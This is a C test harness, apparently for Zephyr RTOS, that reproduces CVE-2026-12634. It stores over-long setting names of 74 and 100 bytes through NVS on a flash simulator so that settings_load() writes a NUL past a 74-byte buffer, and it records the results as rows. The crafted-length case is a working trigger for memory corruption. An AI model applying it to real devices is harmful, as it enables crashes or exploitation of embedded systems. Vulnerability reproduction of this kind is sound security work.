/*
 * R27. CVE-2026-12634: settings_nvs_load() (subsys/settings/src/settings_nvs.c) writes a NUL at name[rc1], where rc1 is
 * the stored length of the name entry, which can exceed the 74-byte array. Entry point: the public settings_load() with
 * the NVS backend on the flash simulator. main() only stores entries. The aborted thread of a crafted case would keep
 * settings_lock, so each boot runs the benign cases and ONE crafted case: CRAFT 1 = name of 74 bytes, 2 = 100 bytes.
 */
#include "harness.h"
#include <zephyr/settings/settings.h>
#include <zephyr/fs/nvs.h>
#ifndef CRAFT
#define CRAFT 1
#endif
/* id of the first name entry of the NVS backend: NVS_NAMECNT_ID (0x8000) + 1 */
#define NAME_ID 0x8001

static volatile int calls;
static void *storage;
static char name[128];

static int h_set(const char *key, size_t len, settings_read_cb read_cb, void *cb_arg)
{
	uint8_t v = 0;

	ARG_UNUSED(key);
	if (len == sizeof(v) && read_cb(cb_arg, &v, sizeof(v)) == sizeof(v) && v == 0x5a) {
		calls++;
	}
	return 0;
}

static struct settings_handler handler = { .name = "a", .h_set = h_set };

static void t_load(void) { res = settings_load(); }

/* Replace the stored name by "a/bbb..." of n bytes (no terminator in flash, as the backend writes it) and load. */
static const char *load_name(size_t n)
{
	ssize_t rc;

	memset(name, 'b', sizeof(name));
	name[0] = 'a';
	name[1] = '/';
	rc = nvs_write(storage, NAME_ID, name, n);
	/* 0 means that the same data was already stored */
	printk("INFO|name_len=%u|nvs_write=%d\n", (unsigned int)n, (int)rc);
	calls = 0;
	return run(t_load, 0);
}

int main(void)
{
	const uint8_t value = 0x5a;
	const size_t craft = (CRAFT == 2) ? 100 : 74;
	int rc_init, rc_reg, rc_save, rc_get;
	const char *o;
	char what[128];

	rc_init = settings_subsys_init();
	rc_reg = settings_register(&handler);
	rc_save = settings_save_one("a/b", &value, sizeof(value));
	rc_get = settings_storage_get(&storage);
	printk("OBJ|name|size=%u|init=%d|register=%d|save=%d|storage=%d|craft=%d\n", (unsigned int)SETTINGS_FULL_NAME_LEN,
	       rc_init, rc_reg, rc_save, rc_get, CRAFT);
	if (rc_init || rc_reg || rc_save || rc_get || storage == NULL) {
		printk("FAIL|setup\n");
		return 0;
	}

	o = load_name(3);
	ROW("CVE-2026-12634", "settings_nvs_load", "name[74]; stored name of 3 bytes (a/b); inside", o);
	printk("INFO|handler_calls=%d\n", calls);
	o = load_name(73);
	ROW("CVE-2026-12634", "settings_nvs_load", "name[74]; stored name of 73 bytes; inside (NUL at the last byte)", o);
	printk("INFO|handler_calls=%d\n", calls);
	o = load_name(craft);
	snprintk(what, sizeof(what), "name[74]; stored name of %u bytes; NUL written at offset %u", (unsigned int)craft,
		 (unsigned int)craft);
	ROW("CVE-2026-12634", "settings_nvs_load", what, o);
	printk("INFO|handler_calls=%d\n", calls);
	printk("DONE|adv_orig_settings_R27\n");
	return 0;
}
